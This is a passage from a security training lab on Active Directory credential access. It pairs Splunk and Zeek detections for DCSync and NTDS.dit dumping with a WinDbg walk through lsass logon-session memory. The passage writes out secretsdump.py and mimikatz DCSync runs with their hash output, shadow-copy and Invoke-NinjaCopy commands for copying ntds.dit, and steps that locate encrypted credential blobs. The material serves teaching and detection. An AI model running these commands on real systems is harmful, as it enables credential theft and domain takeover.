            if self.__justNTLM is False:
                self.__decryptSupplementalInfo(userRecord, userRecord['pmsgOut'][replyVersion]['PrefixTableSrc'][
                    'pPrefixEntry'], keysOutputFile, clearTextOutputFile)

# <SNIP>
```

When running `secretsdump.py` in debug mode to perform DCSync, you can observe calls to `DRSGetNCChanges`, followed by password hash decryption.

```shell
C:\Users\Administrator\Desktop\impacket-master\examples>python secretsdump.py CORP/Administrator:Passw0rd!@127.0.0.1 -just-dc-user Administrator -debug
Impacket v0.12.0.dev1 - Copyright 2023 Fortra

[+] Impacket Library Installation Path: C:\Users\Administrator\AppData\Local\Programs\Python\Python312\Lib\site-packages\impacket-0.12.0.dev1-py3.12.egg\impacket
[*] Dumping Domain Credentials (domain\uid:rid:lmhash:nthash)
[*] Using the DRSUAPI method to get NTDS.DIT secrets
[+] Calling DRSCrackNames for Administrator
[+] Calling DRSGetNCChanges for {cfafb683-930e-4a31-88b8-b8f1ddb38f28}
[+] Entering NTDSHashes.__decryptHash
[+] Decrypting hash for user: CN=Administrator,CN=Users,DC=corp,DC=local
Administrator:500:aad3b435b51404eeaad3b435b51404ee:fc525c9683e8fe067095ba2ddc971889:::
[+] Leaving NTDSHashes.__decryptHash
[+] Entering NTDSHashes.__decryptSupplementalInfo
[+] Leaving NTDSHashes.__decryptSupplementalInfo
[+] Finished processing and printing user's hashes, now printing supplemental information
[*] Kerberos keys grabbed
Administrator:aes256-cts-hmac-sha1-96:e626b54a5ba374d4df883decb8c6386778c3eb1a762d7d95094eecac139ef508
Administrator:aes128-cts-hmac-sha1-96:0f63d69509ae1bb91f7e7aa44d65d6c4
Administrator:des-cbc-md5:6243bfc7198c0804
[*] Cleaning up...
```

---
## NTDS Attacks Detection

<div class="card bg-light">
    <div class="card-body">
        <p class="mb-0">To start the Splunk daemon, run the command below. Once started, the Splunk web interface will be available on port <code>8000</code>.</p>
    </div>
</div>

Building on our earlier analysis of Active Directory and Kerberos internals, we can create detection queries for several stages of this activity, including `NTDS.dit` dumping and replication via `DRSUAPI`.

#### Windows built-in tools used to dump `NTDS.dit`

The following detection query aims to identify Volume Shadow Copy creation using `vssadmin.exe`, as well as Active Directory database snapshots created with `NTDSUtil.exe`. These methods can bypass the lock on `NTDS.dit`, enabling attackers to exfiltrate the Active Directory database or extract password hashes offline.

<div class="card bg-light">
    <div class="card-body">
        <p class="mb-0">Windows normally keeps <code>NTDS.dit</code> locked (in use) by the Directory Services process, so you cannot just copy it like a normal file. <code>vssadmin.exe</code> allows you to overcome this limitation.</p>
    </div>
</div>

```spl
index=main source="WinEventLog:Microsoft-Windows-Sysmon/Operational" EventCode=1 OriginalFileName IN (vssadmin.exe,NTDSUtil.exe)
| table _time, ComputerName, User, CommandLine, ParentCommandLine
```

![](images/module-342-022.png)

The above detection query can be tested with `vssadmin.exe` as follows:

```shell
C:\> vssadmin.exe create shadow /for=C:
```

#### NTFS structure parsing with `Invoke-NinjaCopy`

PowerSploit’s [Invoke-NinjaCopy](https://raw.githubusercontent.com/PowerShellMafia/PowerSploit/master/Exfiltration/Invoke-NinjaCopy.ps1) can copy files from an NTFS volume by opening a read handle to the full volume and then parsing the NTFS on-disk structures. This approach can bypass the lock on `NTDS.dit`, as well as common SACL and DACL controls.

One simple way to detect this is to monitor PowerShell Script Block Logging events that reference `Invoke-NinjaCopy`.

```spl
index=main source="WinEventLog:Microsoft-Windows-PowerShell/Operational" *Invoke-NinjaCopy* EventCode=4104
| table _time, ComputerName, Message
```

![](images/module-342-023.png)

Another option is to extract detection signatures directly from the
[Invoke-NinjaCopy](https://github.com/PowerShellMafia/PowerSploit/blob/master/Exfiltration/Invoke-NinjaCopy.ps1)
source code. A strong candidate is the hardcoded shellcode in
[Invoke-MemoryLoadLibrary](https://github.com/PowerShellMafia/PowerSploit/blob/d943001a7defb5e0d1657085a77a0e78609be58f/Exfiltration/Invoke-NinjaCopy.ps1#L2382-L2400),
which manually invokes `DllMain` on a reflectively loaded DLL by building a small
stub in unmanaged memory, bypassing the Windows loader entirely. Because this stub
is constructed from fixed byte arrays (e.g., `0x53, 0x48, 0x89, 0xe3, 0x66, 0x83,
0xe4, 0x00` on 64-bit), these sequences make reliable YARA or AV signatures: they
must appear verbatim in memory or in any script containing this function, regardless
of variable renaming or obfuscation.

```ps1
$DllMainPtr = Add-SignedIntAsUnsigned ($EffectivePEHandle) ($PEInfo.IMAGE_NT_HEADERS.OptionalHeader.AddressOfEntryPoint)
			
    if ($PEInfo.PE64Bit -eq $true)
    {
        #Shellcode: CallDllMain.asm
        $CallDllMainSC1 = @(0x53, 0x48, 0x89, 0xe3, 0x66, 0x83, 0xe4, 0x00, 0x48, 0xb9)
        $CallDllMainSC2 = @(0xba, 0x01, 0x00, 0x00, 0x00, 0x41, 0xb8, 0x00, 0x00, 0x00, 0x00, 0x48, 0xb8)
        $CallDllMainSC3 = @(0xff, 0xd0, 0x48, 0x89, 0xdc, 0x5b, 0xc3)
    }
    else
    {
        #Shellcode: CallDllMain.asm
        $CallDllMainSC1 = @(0x53, 0x89, 0xe3, 0x83, 0xe4, 0xf0, 0xb9)
        $CallDllMainSC2 = @(0xba, 0x01, 0x00, 0x00, 0x00, 0xb8, 0x00, 0x00, 0x00, 0x00, 0x50, 0x52, 0x51, 0xb8)
        $CallDllMainSC3 = @(0xff, 0xd0, 0x89, 0xdc, 0x5b, 0xc3)
    }
    $SCLength = $CallDllMainSC1.Length + $CallDllMainSC2.Length + $CallDllMainSC3.Length + ($PtrSize * 2)
    $SCPSMem = [System.Runtime.InteropServices.Marshal]::AllocHGlobal($SCLength)
    $SCPSMemOriginal = $SCPSMem
```


We can therefore craft the following Splunk query to search PowerShell Script Block Logging events for the simultaneous presence of the three byte arrays from the 64-bit stub.

```spl
index=main source="WinEventLog:Microsoft-Windows-PowerShell/Operational" EventCode=4104 "*@(0x53, 0x48, 0x89, 0xe3, 0x66, 0x83, 0xe4, 0x00, 0x48, 0xb9)*" AND "*@(0xba, 0x01, 0x00, 0x00, 0x00, 0x41, 0xb8, 0x00, 0x00, 0x00, 0x00, 0x48, 0xb8)*" AND "*@(0xff, 0xd0, 0x48, 0x89, 0xdc, 0x5b, 0xc3)*"
| table _time, ComputerName, Path, Message
```

![](images/module-342-024.png)

The above detection rule can be triggered using the `Invoke-NinjaCopy` script as follows.

```powershell
PS C:\Users\Administrator\Desktop> Invoke-NinjaCopy -Path "c:\windows\ntds\ntds.dit" -LocalDestination "c:\windows\temp\ntds.dit"
```

#### DCSync Detection

A DCSync attack can be detected through "Event ID [`4662`, **An operation was performed on an object**](https://learn.microsoft.com/en-us/previous-versions/windows/it-pro/windows-10/security/threat-protection/auditing/event-4662)" (this requires Advanced Audit Policy configuration and a correctly configured SACL). Specifically, we can look for extended-rights GUIDs associated with [DS-Replication-Get-Changes](https://learn.microsoft.com/en-us/windows/win32/adschema/r-ds-replication-get-changes), [DS-Replication-Get-Changes-All](https://learn.microsoft.com/en-us/windows/win32/adschema/r-ds-replication-get-changes-all) (`1131f6ad-9c07-11d1-f79f-00c04fc2dcd2`), or [DS-Replication-Get-Changes-In-Filtered-Set](https://learn.microsoft.com/en-us/windows/win32/adschema/r-ds-replication-get-changes-in-filtered-set).

![](images/module-342-026.png)

![](images/module-342-025.png)


The Active Directory extended rights to monitor in order to identify a DCSync attack are the following: 

| Extended Right | GUID | Role in DCSync |
|---|---|---|
| `DS-Replication-Get-Changes` | `1131f6aa-9c07-11d1-f79f-00c04fc2dcd2` | Replicate standard (non-secret) object attributes |
| `DS-Replication-Get-Changes-All` | `1131f6ad-9c07-11d1-f79f-00c04fc2dcd2` | Replicate secret attributes (password hashes, Kerberos keys) |
| `DS-Replication-Synchronize` | `1131f6ab-9c07-11d1-f79f-00c04fc2dcd2` | Trigger synchronization between Domain Controllers |

Because Event `4662` is quite verbose, it is blacklisted by default in the official Splunk for Windows `Technology Add-on (TA)`.

```shell
C:\>type "C:\Program Files\Splunk\etc\apps\Splunk_TA_windows\default\inputs.conf" | findstr /I 4662

blacklist1 = EventCode="4662" Message="Object Type:(?!\s*groupPolicyContainer)"
```

If you want this event to be ingested into Splunk, you must remove `4662` from the blacklist.


You can trigger Event `4662` by performing a **DCSync** attack using `mimikatz.exe` or `secretsdump.py`.

```shell
mimikatz # lsadump::dcsync /domain:corp.local /user:Administrator
[DC] 'corp.local' will be the domain
[DC] 'DC01.corp.local' will be the DC server
[DC] 'Administrator' will be the user account
[rpc] Service  : ldap
[rpc] AuthnSvc : GSS_NEGOTIATE (9)

Object RDN           : Administrator

** SAM ACCOUNT **

SAM Username         : Administrator
Account Type         : 30000000 ( USER_OBJECT )
User Account Control : 00010200 ( NORMAL_ACCOUNT DONT_EXPIRE_PASSWD )
Account expiration   :
Password last change : 11/22/2023 2:22:26 PM
Object Security ID   : S-1-5-21-1635562852-2158749973-1976742013-500
Object Relative ID   : 500

Credentials:
  Hash NTLM: fc525c9683e8fe067095ba2ddc971889

Supplemental Credentials:
* Primary:NTLM-Strong-NTOWF *
    Random Value : 69696b1f4fc336d4df10d158b9b38d7d

* Primary:Kerberos-Newer-Keys *
    Default Salt : WIN-5H91BFDQ44TAdministrator
    Default Iterations : 4096
    Credentials
      aes256_hmac       (4096) : e626b54a5ba374d4df883decb8c6386778c3eb1a762d7d95094eecac139ef508
      aes128_hmac       (4096) : 0f63d69509ae1bb91f7e7aa44d65d6c4
      des_cbc_md5       (4096) : 6243bfc7198c0804

* Packages *
    NTLM-Strong-NTOWF

* Primary:Kerberos *
    Default Salt : WIN-5H91BFDQ44TAdministrator
    Credentials
      des_cbc_md5       : 6243bfc7198c0804
```


### Leveraging Zeek (Informational)

Since **DCSync** relies on **RPC** to communicate with the **Directory Replication Service (DRS)**, you can also spot this behavior in [**Zeek RPC logs**](https://docs.zeek.org/en/lts/scripts/base/protocols/dce-rpc/main.zeek.html).

```spl
index=zeek sourcetype="bro:dce_rpc:json" endpoint="drsuapi" operation=DRSGetNCChanges
| stats count by _time, id.orig_h, id.resp_h, operation
```

![](images/module-342-027.png)

On Windows, calls to the **DRSUAPI** RPC interface (`E3514235-4B06-11D1-AB04-00C04FC2DCD2`) can also be audited by enabling **Audit RPC Events** setting and configuring the appropriate audit policy filter.


# LSA Credentials Internals
---

<div class="card bg-light">
    <div class="card-body">
        <p class="mb-0">For this section, you will need both the <code>ACADEMY-CATA-CREDACCESS1</code> and <code>ACADEMY-CATA-CREDACCESS2</code> machines. Scroll to the bottom of the section and click "<code>Click here to spawn the target system!</code>". Then, connect to the target IP over RDP using the provided credentials. Most of the actions and commands from this point through the end of the section can be reproduced on the target system, giving you a clearer and more complete understanding of the topics covered.</p>
    </div>
</div>


<u>Within the test VM, we can locate the compiled sample program and tools at the following paths:</u>

- **logonsessions.exe**: `C:\Users\Administrator\Desktop\SysinternalsSuite\logonsessions.exe` on `ACADEMY-CATA-CREDACCESS1`
- **SynTypes.js**: `C:\Users\Administrator\Desktop\SynTypes.js` on `ACADEMY-CATA-CREDACCESS2`
- **lsasrv_structs.h**: `C:\Users\Administrator\Desktop\lsasrv_structs.h` on `ACADEMY-CATA-CREDACCESS2`

---
After a user successfully authenticates (for example, via Kerberos or the `MSV1_0` authentication package), the authentication package running inside the **Local Security Authority Subsystem Service** (`lsass.exe`) registers a new **LSA logon session**, identified by a **Logon Session LUID**. It then reports logon metadata back to the **Local Security Authority (LSA)**, including the authenticated user's SID, logon type, authentication package name, and token-related attributes. Using this information, the LSA builds a Windows access token that contains the user's SID, group SIDs, privileges, integrity level, and other security attributes. This token becomes the **primary token** for the user’s initial process and can later be duplicated for child processes as needed. To quickly inspect the currently registered logon sessions and their properties, you can use the Sysinternals utility `logonsessions.exe`.

The following command runs `logonsessions.exe` locally on the target and prints each active logon session along with its LUID, account, logon type, and authentication package, giving you a high-level view of what `lsass.exe` is currently tracking.

```shell
C:\Users\Administrator\Desktop\SysinternalsSuite>logonsessions.exe

LogonSessions v1.41 - Lists logon session information
Copyright (C) 2004-2020 Mark Russinovich
Sysinternals - www.sysinternals.com


 Logon session 00000000:000003e7:
    User name:    CORP\DC01$
    Auth package: Negotiate
    Logon type:   (none)
    Session:      0
    Sid:          S-1-5-18
    Logon time:   4/3/2026 3:28:59 PM
    Logon server:
    DNS Domain:   corp.local
    UPN:          DC01$@corp.local

 Logon session 00000000:0000e153:
    User name:    Font Driver Host\UMFD-1
    Auth package: Negotiate
    Logon type:   Interactive
    Session:      1
    Sid:          S-1-5-96-0-1
    Logon time:   4/3/2026 3:29:01 PM
    Logon server:
    DNS Domain:
    UPN:

 Logon session 00000000:0000e183:
    User name:    Font Driver Host\UMFD-0
    Auth package: Negotiate
    Logon type:   Interactive
    Session:      0
    Sid:          S-1-5-96-0-0
    Logon time:   4/3/2026 3:29:01 PM
    Logon server:
    DNS Domain:
    UPN:

 Logon session 00000000:0000e270:
    User name:    Font Driver Host\UMFD-0
    Auth package: Negotiate
    Logon type:   Interactive
    Session:      0
    Sid:          S-1-5-96-0-0
    Logon time:   4/3/2026 3:29:01 PM
    Logon server:
    DNS Domain:
    UPN:

    <SNIP>
```

To enable seamless access to remote resources without prompting the user for credentials each time, the authentication package may also cache credential material inside the **LSA logon session**. Depending on the provider and logon type, this material can include **NTLM credential data** (for example, NT hashes) and/or **Kerberos credentials** (for example, TGTs and service tickets). This per-session credential blob is encrypted in memory using keys derived by `lsass.exe`, typically using **3DES** or **AES**, and is stored alongside the session state in an undocumented `LogonSessionList` structure that links together active LSA logon sessions.

To examine how `lsass.exe` stores and protects logon session data in memory, we will use **WinDbg** to attach to the target and inspect the relevant user-mode structures while the system is running.

<div class="card bg-light">
    <div class="card-body">
        <p class="mb-0">Use <code>ACADEMY-CATA-CREDACCES2</code> as the debugger host to perform Windows kernel debugging on <code>ACADEMY-CATA-CREDACCES1</code>.</p>
    </div>
</div>

Start **WinDbg** as in the Windows logon analysis workflow, perform an interactive logon on the target host to create a fresh **LSA logon session**, and then select `Debug -> Break` to pause execution. Next, switch the debugging context to the `lsass.exe` process and reload the user-mode symbols so WinDbg can resolve `lsass.exe` and `lsasrv.dll` symbols reliably.

The commands below locate the `lsass.exe` process (`!process`), switch the debugger context to that process (`.process`), continue execution until the context switch takes effect (`g`), then reload user-mode symbols (`.reload /user`) and verify symbol resolution by listing exports (`x lsass!*`).

```shell
0: kd> !process 0 0 lsass.exe
Target is not responding.  Attempting to reconnect...
PROCESS ffffa60fcb543080
    SessionId: 0  Cid: 029c    Peb: 49c850000  ParentCid: 01fc
    DirBase: 112e4d000  ObjectTable: ffff950b38d03000  HandleCount: 1984.
    Image: lsass.exe


0: kd> .process /r /i /p ffffa60fcb543080
Target is not responding.  Attempting to reconnect...
You need to continue execution (press 'g' <enter>) for the context
to be switched. When the debugger breaks in again, you will be in
the new process context.


0: kd> g
Break instruction exception - code 80000003 (first chance)
nt!DbgBreakPointWithStatus:
fffff801`6b01edc0 cc              int     3


0: kd> .reload /user
Loading User Symbols
..........Unable to read NT module Base Name string at 000001df`1f416738 - Win32 error 0n30
......................................................
........................................................


1: kd> x lsass!*
Target is not responding.  Attempting to reconnect...
00007ff6`177e3c90 lsass!LsapMakePipeSD (void)
00007ff6`177e3410 lsass!SetKsecEvent (void)
00007ff6`177e1510 lsass!AsyncWorkerThreadCallback (void)
00007ff6`177e27b0 lsass!InitializeAsyncKsec (void)
00007ff6`177e3750 lsass!LsapLookupRpcInit (void)
00007ff6`177e2670 lsass!LsapOpenKsec (void)
00007ff6`177e3320 lsass!LsapCreateLsaExtension (void)
<...>
```

Once symbols are available, the next step is to locate the head pointer for the logon-session linked list. The `dq` command below dumps the memory at `lsasrv!LogonSessionList`, which should contain pointers that link the active logon sessions together.

```shell
1: kd> dq lsasrv!LogonSessionList
Target is not responding.  Attempting to reconnect...
00007ff9`18833f90  000001df`26634b00 000001df`1f42ccd0
00007ff9`18833fa0  000001df`2656a310 000001df`1f420c00
00007ff9`18833fb0  00000000`00000000 00000000`00000000
00007ff9`18833fc0  00000000`00000000 00000000`00000000
00007ff9`18833fd0  00000000`00000000 00000000`00000000
00007ff9`18833fe0  00000000`00000000 00000000`00000000
00007ff9`18833ff0  00000000`00000000 00000000`00000000
00007ff9`18834000  00000000`00000000 00000000`00000000
```

The following structures reflect a widely used reverse-engineered view of how MSV1_0 logon session entries and credential chains are represented in memory. They are commonly referenced by tooling that parses LSA/MSV credentials, and they provide the field layout that we will use when interpreting the list entries we traverse from `lsasrv!LogonSessionList`.

```c
typedef struct _KIWI_MSV1_0_LIST_63 {
    PVOID Flink;
    PVOID Blink;
    PVOID unk0;
    ULONG unk1;
    ULONG _pad1;
    PVOID unk2;
    ULONG unk3;
    ULONG unk4;
    ULONG unk5;
    ULONG _pad2;
    PVOID hSemaphore6;
    PVOID unk7;
    PVOID hSemaphore8;
    PVOID unk9;
    PVOID unk10;
    ULONG unk11;
    ULONG unk12;
    PVOID unk13;
    ULONG LocallyUniqueIdentifier_Low;   
    ULONG LocallyUniqueIdentifier_High;
    ULONG SecondaryLUID_Low;
    ULONG SecondaryLUID_High;
    UCHAR waza;
    ULONG _pad3;
    UNICODE_STRING UserName;
    UNICODE_STRING Domain;
    PVOID unk14;
    PVOID unk15;
    UNICODE_STRING Type;
    PVOID pSid;
    ULONG LogonType;
    ULONG _pad4;
    PVOID unk18;
    ULONG Session;
    ULONG _pad5;
    ULONG LogonTime_Low;                
    ULONG LogonTime_High;
    UNICODE_STRING LogonServer;
    PVOID Credentials;
    PVOID unk19;
    PVOID unk20;
    PVOID unk21;
    ULONG unk22;
    ULONG unk23;
    ULONG unk24;
    ULONG unk25;
    ULONG unk26;
    PVOID unk27;
    PVOID unk28;
    PVOID unk29;
    PVOID CredentialManager;
} KIWI_MSV1_0_LIST_63;
```

This structure represents the first hop in the credential chain referenced by a logon session entry. It links to one or more packages and, ultimately, to the primary credentials for that session.

```c
typedef struct _KIWI_MSV1_0_CREDENTIALS {
    PVOID next;                      
    PVOID unkPtr;                 
    ULONG AuthenticationPackageId;
    ULONG _pad;                    
    PVOID PrimaryCredentials;      
} KIWI_MSV1_0_CREDENTIALS;
```

This structure models the primary credential node. Its `Credentials` field typically points to an encrypted or protected blob that can be decrypted in-memory by `lsass.exe` using internal keys.

```c
typedef struct _KIWI_MSV1_0_PRIMARY_CREDENTIALS {
    PVOID next;              
    ANSI_STRING Primary;
    UNICODE_STRING Credentials;
} KIWI_MSV1_0_PRIMARY_CREDENTIALS;
```

WinDbg’s [Synthetic Types](https://github.com/microsoft/WinDbg-Samples/blob/master/SyntheticTypes/readme.md) plugin lets you define C-style structures in a header file and instantiate them directly through WinDbg’s data model. The commands below load the JavaScript helper via `.scriptload` and import the type definitions from a local header so that `dx` can treat raw pointers as properly typed instances.

```shell
.scriptload C:\Users\Administrator\Desktop\SynTypes.js

1: kd> dx -r1 Debugger.Utility.Analysis.SyntheticTypes.ReadHeader("C:\\Users\\Administrator\\Desktop\\lsasrv_structs.h", "lsasrv")

"lsasrv")                 : C:\Windows\system32\lsasrv.dll(lsasrv_structs.h)
    Module           : C:\Windows\system32\lsasrv.dll [Force Symbol Reload]
    Header           : lsasrv_structs.h
    Types     
```

With the types loaded, we can traverse the linked list behind `lsasrv!LogonSessionList`. The expression below uses `FromListEntry` to walk the `_LIST_ENTRY` chain and collects the `Flink` pointers so that we can later treat each pointer as a `_KIWI_MSV1_0_LIST_63` instance.

```shell
1: kd> dx @$flinkPoiList = Debugger.Utility.Collections.FromListEntry(*(nt!_LIST_ENTRY*)&lsasrv!LogonSessionList, "nt!_LIST_ENTRY", "Flink").Select(t => (void**)&t.Flink)

    [0x0]            : 0x1df266345a0 [Type: void * *]
    [0x1]            : 0x1df26636080 [Type: void * *]
    [0x2]            : 0x1df26637b60 [Type: void * *]
    [0x3]            : 0x1df26634b00 [Type: void * *]
    [0x4]            : 0x1df26634850 [Type: void * *]
    [0x5]            : 0x1df26636df0 [Type: void * *]
    [0x6]            : 0x1df26569040 [Type: void * *]
    [0x7]            : 0x1df26569b00 [Type: void * *]
    [0x8]            : 0x1df20c56160 [Type: void * *]
    [0x9]            : 0x1df1f4f4660 [Type: void * *]
    [0xa]            : 0x1df1f42ccd0 [Type: void * *]
```

The next expression instantiates each list entry as a `_KIWI_MSV1_0_LIST_63` structure and extracts the `LogonType` field. This gives a quick distribution of logon types across the active sessions currently tracked by `lsass.exe`.

```shell
1: kd> dx @$flinkPoiList.Select(a => Debugger.Utility.Analysis.SyntheticTypes.CreateInstance("_KIWI_MSV1_0_LIST_63", (__int64)a)).Select(t => t.LogonType)
           
    [0x0]            : 0x3
    [0x1]            : 0x3
    [0x2]            : 0x3
    [0x3]            : 0x3
    [0x4]            : 0x5
    [0x5]            : 0x3
    [0x6]            : 0x2
    [0x7]            : 0x3
    [0x8]            : 0x5
    [0x9]            : 0x2
    [0xa]            : 0x0
```

As a reference, the following table summarizes common Windows **logon type** values and what each one represents, which helps you interpret LSA logon sessions and assess whether credential material is likely to be present in memory.

| Value      | Name                    | Description                                                                                                                    |
| ---------- | ----------------------- | ------------------------------------------------------------------------------------------------------------------------------ |
| `0x2` (2)  | Interactive             | Local keyboard logon (console, RDP with full session)                                                                          |
| `0x3` (3)  | Network                 | Accessing a network resource (SMB share, `net use`, WMI, etc.), and typically no credentials are cached in memory              |
| `0x4` (4)  | Batch                   | Scheduled tasks and batch jobs                                                                                                 |
| `0x5` (5)  | Service                 | Windows service running under a specific account                                                                               |
| `0x7` (7)  | Unlock                  | Workstation unlock (screen saver)                                                                                              |
| `0x8` (8)  | NetworkCleartext        | Network logon with cleartext credentials (IIS Basic Auth, `net use /u` with a password), and credentials are present in memory |
| `0x9` (9)  | NewCredentials          | `runas /netonly`, where the local token is unchanged but different credentials are used for network access                     |
| `0xA` (10) | RemoteInteractive       | RDP/Terminal Services full interactive session                                                                                 |
| `0xB` (11) | CachedInteractive       | Interactive logon using cached domain credentials (offline)                                                                    |
| `0xC` (12) | CachedRemoteInteractive | Cached RDP logon                                                                                                               |
| `0xD` (13) | CachedUnlock            | Unlock using cached credentials                                                                                                |


To map sessions back to users, we can extract the `UserName.Buffer` field from each typed entry. This is useful for quickly identifying which principals correspond to interesting logon types (for example, service accounts or interactive users).

```shell
1: kd> dx -r1 @$flinkPoiList.Select(a => Debugger.Utility.Analysis.SyntheticTypes.CreateInstance("_KIWI_MSV1_0_LIST_63", (__int64)a)).Select(t => t.UserName.Buffer)

    [0x0]            : 0x1df25dffac0 : "DC01$" [Type: wchar_t *]
    [0x1]            : 0x1df250cc490 : "DC01$" [Type: wchar_t *]
    [0x2]            : 0x1df2663c850 : "DC01$" [Type: wchar_t *]
    [0x3]            : 0x1df25dff740 : "DC01$" [Type: wchar_t *]
    [0x4]            : 0x1df250e08e0 : "svc-splunk" [Type: wchar_t *]
    [0x5]            : 0x1df2663c530 : "DC01$" [Type: wchar_t *]
    [0x6]            : 0x1df25dff640 : "UMFD-2" [Type: wchar_t *]
    [0x7]            : 0x1df25dffb50 : "DC01$" [Type: wchar_t *]
    [0x8]            : 0x1df20c74700 : "DC01$" [Type: wchar_t *]
    [0x9]            : 0x1df20c74370 : "UMFD-1" [Type: wchar_t *]
    [0xa]            : 0x0 [Type: wchar_t *]
```

To determine which sessions actually have credential material attached, we can extract the `Credentials` pointer from each logon session entry. A non-zero pointer indicates that a credential chain exists for that session and can be further traversed.

```shell
1: kd> dx @$flinkPoiList.Select(a => Debugger.Utility.Analysis.SyntheticTypes.CreateInstance("_KIWI_MSV1_0_LIST_63", (__int64)a)).Select(t => t.Credentials)

    [0x0]            : 0x0 [Type: void *]
    [0x1]            : 0x0 [Type: void *]
    [0x2]            : 0x1df250e1100 [Type: void *]
    [0x3]            : 0x0 [Type: void *]
    [0x4]            : 0x1df2661dce0 [Type: void *]
    [0x5]            : 0x0 [Type: void *]
    [0x6]            : 0x1df20c88a20 [Type: void *]
    [0x7]            : 0x1df20c887e0 [Type: void *]
    [0x8]            : 0x1df1f44ba40 [Type: void *]
```

To focus only on relevant entries, the query below builds a compact view per session and filters out records where `UserName` or `Credentials` is `null`. This produces a shortlist of sessions that are more likely to contain extractable credential blobs.

```shell
1: kd> dx -g @$flinkPoiList.Select(a => Debugger.Utility.Analysis.SyntheticTypes.CreateInstance("_KIWI_MSV1_0_LIST_63", (__int64)a)).Select(t => new { UserName = t.UserName.Buffer, LogonType = t.LogonType, LogonServer = t.LogonServer.Buffer, Domain = t.Domain.Buffer, Credentials = t.Credentials }).Where(c => c.Credentials != 0 && c.UserName != 0)

=================================================================================================================================================
=          = (+) UserName                    = LogonType = (+) LogonServer           = (+) Domain                            = Credentials      =
=================================================================================================================================================
= [0x0]    - 0x1df250e08e0 : "svc-splunk"    - 0x5       - 0x1df2655bab0 : "DC01"    - 0x1df2655bbf0 : "CORP"                - 0x1df250e1100    =
= [0x1]    - 0x1df25dff640 : "UMFD-2"        - 0x0       - 0x0                       - 0x1df265ff2d0 : "Font Driver Host"    - 0x1df2661dce0    =
= [0x2]    - 0x1df20c74700 : "DC01$"         - 0x5       - 0x0                       - 0x1df20c74760 : "CORP"                - 0x1df20c88a20    =
= [0x3]    - 0x1df20c74370 : "UMFD-1"        - 0x2       - 0x0                       - 0x1df1f454da0 : "Font Driver Host"    - 0x1df20c887e0    =
=================================================================================================================================================
```

In this layout, `t.Credentials` points to a `_KIWI_MSV1_0_CREDENTIALS` chain, and the primary credential pointer can be reached via a fixed offset. The expression below follows the pointer chain and resolves the `PrimaryCredentials` field, then extracts the underlying `Credentials.Buffer`, which points to the encrypted credential blob associated with the session. The offset `p.Credentials + 0x10` lets us obtain the direct address of the encrypted Primary Credentials blob we are interested in by skipping the first bytes of the `"Primary"` string that always precedes the blob.

```shell
1: kd> dx -g @$flinkPoiList.Select(a => Debugger.Utility.Analysis.SyntheticTypes.CreateInstance("_KIWI_MSV1_0_LIST_63", (__int64)a)).Select(t => new { UserName = t.UserName.Buffer, Credentials = t.Credentials }).Where(c => c.Credentials != 0 && c.UserName != 0).Select(p => new { UserName = p.UserName, PrimaryCredentials = (__int64)Debugger.Utility.Analysis.SyntheticTypes.CreateInstance("_KIWI_MSV1_0_PRIMARY_CREDENTIALS", (__int64)*(void**)(__int64)(p.Credentials + 0x10)).Credentials.Buffer }),x

===================================================================
=          = (+) UserName                    = PrimaryCredentials =
===================================================================
= [0x0]    - 0x1df250e08e0 : "svc-splunk"    - 0x1df25006070      =
= [0x1]    - 0x1df25dff640 : "UMFD-2"        - 0x1df1f46c5b0      =
= [0x2]    - 0x1df20c74700 : "DC01$"         - 0x1df20c56b20      =
= [0x3]    - 0x1df20c74370 : "UMFD-1"        - 0x1df1f4f11a0      =
===================================================================
```

The command below uses `db` to dump the raw bytes at the `PrimaryCredentials` buffer address. At this stage, the data is still protected, and you should expect the output to look like high-entropy ciphertext rather than readable strings or obvious hashes.

```shell
1: kd> db 0x1df25006070 L0n416

000001df`25006070  e4 47 38 4d f3 e3 6e 95-d0 a8 42 4e 25 b3 16 07  .G8M..n...BN%...
000001df`25006080  86 ac 92 79 13 ef cd 25-66 ec 72 36 d4 6c 67 ef  ...y...%f.r6.lg.
000001df`25006090  6c a1 25 de e4 41 ac 84-0d 44 64 40 0f 1a da ba  l.%..A...Dd@....
000001df`250060a0  21 71 2c e9 6e 0e 47 c2-1f 6a 31 ee f5 30 cc 79  !q,.n.G..j1..0.y
000001df`250060b0  bb bf e1 52 9f 89 0b b1-ea dc 96 aa 94 44 fc 98  ...R.........D..
000001df`250060c0  d5 85 25 c3 59 55 8d ac-6e 70 04 c8 c9 e9 ff d5  ..%.YU..np......
000001df`250060d0  0f ec 81 d0 c3 f8 6f e9-a1 5f 68 40 e9 cb 14 6f  ......o.._h@...o
000001df`250060e0  26 c7 24 3b d7 0d 61 2d-35 80 2a b7 fe 96 49 ad  &.$;..a-5.*...I.
000001df`250060f0  93 fe 2e e8 66 cf 68 b3-0f 44 b0 a2 19 4a 6f 74  ....f.h..D...Jot
000001df`25006100  4f 2d 35 9f c1 d0 bc 03-a3 11 95 74 1e e6 87 af  O-5........t....
000001df`25006110  46 0c fa 6b ba 41 20 74-3a 67 28 81 1e 61 e8 9e  F..k.A t:g(..a..
000001df`25006120  c7 c0 42 cd e8 7b fc 30-40 40 99 bb bc 96 af 37  ..B..{.0@@.....7
000001df`25006130  7a c9 0e 66 f2 4a c7 10-fb e4 fb e6 48 ad c9 c6  z..f.J......H...
000001df`25006140  69 bd 53 03 ae b9 4f be-da 88 f1 5c 9f ac e5 f7  i.S...O....\....
000001df`25006150  41 25 9c ef c2 58 bf be-78 b2 0a d1 42 c2 54 47  A%...X..x...B.TG
000001df`25006160  3e 25 de f1 27 48 7d a2-3d 43 8e 74 81 9d e6 5e  >%..'H}.=C.t...^
000001df`25006170  b7 11 91 79 e2 00 5e c4-98 86 06 5a ad 3f d6 93  ...y..^....Z.?..
000001df`25006180  40 6f 05 93 4d 30 5e 51-53 c7 f0 bb 36 07 b4 cf  @o..M0^QS...6...
000001df`25006190  df f7 f8 47 e2 31 79 bc-3a d9 92 bd 1a a6 2a c1  ...G.1y.:.....*.
000001df`250061a0  0f f2 77 e4 2a 3a c3 15-31 5f 85 c7 5d 13 2e 9e  ..w.*:..1_..]...
000001df`250061b0  e8 dd f0 0b c6 53 45 e8-16 c4 c5 54 cf f1 f0 27  .....SE....T...'
000001df`250061c0  1d 1b db 21 83 b9 d9 9e-c7 05 54 11 0d 3f fe a6  ...!......T..?..
000001df`250061d0  a8 27 3c 3c 51 94 61 ec-ed 98 3a 1e 81 a2 a4 b0  .'<<Q.a...:.....
000001df`250061e0  d3 ca a8 ff 44 ce 66 b8-4f da 19 49 78 9a 12 72  ....D.f.O..Ix..r
